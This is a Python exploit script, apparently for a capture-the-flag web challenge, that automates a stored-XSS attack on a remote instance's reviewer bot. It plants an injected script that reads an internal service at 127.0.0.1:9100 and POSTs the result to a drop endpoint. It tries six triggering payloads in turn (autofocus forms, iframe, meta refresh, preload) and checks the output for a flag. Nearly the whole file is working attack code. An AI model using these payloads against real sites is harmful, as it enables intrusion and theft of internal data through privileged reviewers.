#!/usr/bin/env python3
from __future__ import annotations

import html
import importlib.util
import json
import re
import struct
import time
import urllib.parse
from pathlib import Path


ROOT = Path(__file__).resolve().parent
JSON_OUT = ROOT / "106_remote_reviewer_malformed_post_bridge.json"
TEXT_OUT = ROOT / "106_remote_reviewer_malformed_post_bridge.out"
MARKER = "COD106_REMOTE_REVIEWER_BRIDGE"


def load(name: str, file: str):
    spec = importlib.util.spec_from_file_location(name, ROOT / file)
    if spec is None or spec.loader is None:
        raise RuntimeError(f"cannot load {file}")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


remote17 = load("remote17_for_106", "17_remote_instance_surface_probe.py")
remote85 = load("remote85_for_106", "85_remote_midspan_header_oracle.py")
remote28 = load("remote28_for_106", "28_remote_reviewer_payload_probe.py")


def raw_name() -> bytes:
    return b"''''" + struct.pack("<H", 0x1800)


def create_raw_view(web: str, markup: str, slot_label: str) -> str:
    loc = remote17.create_note(web, raw_name(), b"", "codex106-" + slot_label[:40])
    if not loc:
        raise RuntimeError("draft failed for " + slot_label)
    return loc + "&" + urllib.parse.urlencode({"carry": markup})


def script_for(slot: str) -> str:
    q = urllib.parse.quote(slot)
    return (
        "<script>"
        "fetch('http://127.0.0.1:9100/archive/receipt')"
        ".then(r=>r.text())"
        f".then(t=>fetch('/drop.php?slot={q}',{{method:'POST',body:{json.dumps(MARKER + ':')}+t}}))"
        f".catch(e=>fetch('/drop.php?slot={q}',{{method:'POST',body:'ERR:'+e}}))"
        "</script>"
    )


def target_path_for(web: str, label: str, slot: str) -> str:
    target_loc = create_raw_view(web, script_for(slot), "target-" + label)
    parsed = urllib.parse.urlparse(target_loc)
    return parsed.path + ("?" + parsed.query if parsed.query else "")


def parent_payloads(target_path: str) -> list[tuple[str, str]]:
    target = html.escape(target_path, quote=True)
    return [
        ("submit_autofocus_multipart", f'<form method="post" enctype="multipart/form-data" action="{target}"><input name=x value=1><input type=submit autofocus value=go></form>'),
        ("image_autofocus_multipart", f'<form method="post" enctype="multipart/form-data" action="{target}"><input name=x value=1><input type=image src="/assets/app.css" autofocus></form>'),
        ("button_autofocus_multipart", f'<form id=f method="post" enctype="multipart/form-data" action="{target}"><input name=x value=1></form><button form=f autofocus>go</button>'),
        ("iframe_get_target", f'<iframe src="{target}"></iframe>'),
        ("meta_get_target", f'<meta http-equiv="refresh" content="0;url={target}">'),
        ("preload_get_target", f'<link rel="preload" as="fetch" crossorigin href="{target}">'),
    ]


def submit_and_poll(web: str, review: str, internal_url: str, slot: str) -> dict:
    before = remote28.read_drop(web, slot)
    review_result = remote28.submit_review(review, internal_url)
    observations = []
    for delay in (6, 10, 10):
        time.sleep(delay)
        observations.append({"t_plus": sum(o.get("delay", 0) for o in observations) + delay, "delay": delay, "value": remote28.read_drop(web, slot)})
    after = observations[-1]["value"] if observations else before
    return {
        "before": before,
        "review": review_result,
        "observations": observations,
        "after": after,
        "hit": bool(after),
        "has_marker": MARKER in after,
        "has_flag": bool(re.search(r"NHNC\{[^}\r\n]{1,200}\}", after)),
    }


def main() -> int:
    report: dict = {"approach": "remote reviewer bridge test for malformed-POST CSP-free view primitive", "marker": MARKER, "results": []}
    rc = 0
    start_report: dict = {}
    try:
        start_report, web_url = remote85.start_remote_instance()
        report["start"] = start_report
        report["web_url"] = web_url
        urls = start_report.get("urls", {})
        review_url = urls.get("review") or urls.get("Review") or next((v for k, v in urls.items() if "review" in str(k).lower()), "")
        report["review_url"] = review_url
        if not web_url or not review_url:
            rc = 1
            return rc

        for base_label in ["submit", "image", "button", "iframe", "meta", "preload"]:
            slot = "codex106_" + base_label
            target_path = target_path_for(web_url, base_label, slot)
            payload_map = dict(parent_payloads(target_path))
            label = {
                "submit": "submit_autofocus_multipart",
                "image": "image_autofocus_multipart",
                "button": "button_autofocus_multipart",
                "iframe": "iframe_get_target",
                "meta": "meta_get_target",
                "preload": "preload_get_target",
            }[base_label]
            parent_loc = create_raw_view(web_url, payload_map[label], "parent-" + label)
            parent_path = urllib.parse.urlparse(parent_loc).path + "?" + urllib.parse.urlparse(parent_loc).query
            internal = "http://127.0.0.1:8080" + parent_path
            row = {
                "label": label,
                "slot": slot,
                "target_path": target_path,
                "parent_path": parent_path,
                "internal_url": internal,
            }
            row.update(submit_and_poll(web_url, review_url, internal, slot))
            report["results"].append(row)
            if row.get("has_flag"):
                break
    except Exception as exc:
        report["exception"] = {"type": type(exc).__name__, "message": str(exc)}
        rc = 1
    finally:
        try:
            if start_report:
                remote85.delete_remote_instance(start_report)
        except Exception as exc:
            report["delete_exception"] = {"type": type(exc).__name__, "message": str(exc)}
        report["delete"] = start_report.get("delete_response") if start_report else None
        report["summary"] = {
            "hit_labels": [r["label"] for r in report.get("results", []) if r.get("hit")],
            "flag_labels": [r["label"] for r in report.get("results", []) if r.get("has_flag")],
            "marker_labels": [r["label"] for r in report.get("results", []) if r.get("has_marker")],
        }
        JSON_OUT.write_text(json.dumps(report, indent=2, sort_keys=True), encoding="utf-8")
        lines = [
            "# remote reviewer malformed POST bridge",
            f"web_url={report.get('web_url')}",
            f"review_url={report.get('review_url')}",
            f"summary={json.dumps(report.get('summary'), sort_keys=True)}",
            f"exception={report.get('exception')} delete={report.get('delete')}",
        ]
        for r in report.get("results", []):
            lines.append(f"{r['label']}: review_status={r.get('review', {}).get('status')} hit={r.get('hit')} marker={r.get('has_marker')} flag={r.get('has_flag')} after={r.get('after')[:120]!r}")
        TEXT_OUT.write_text("\n".join(lines) + "\n", encoding="utf-8")
        print(TEXT_OUT.read_text())
    return rc


if __name__ == "__main__":
    raise SystemExit(main())
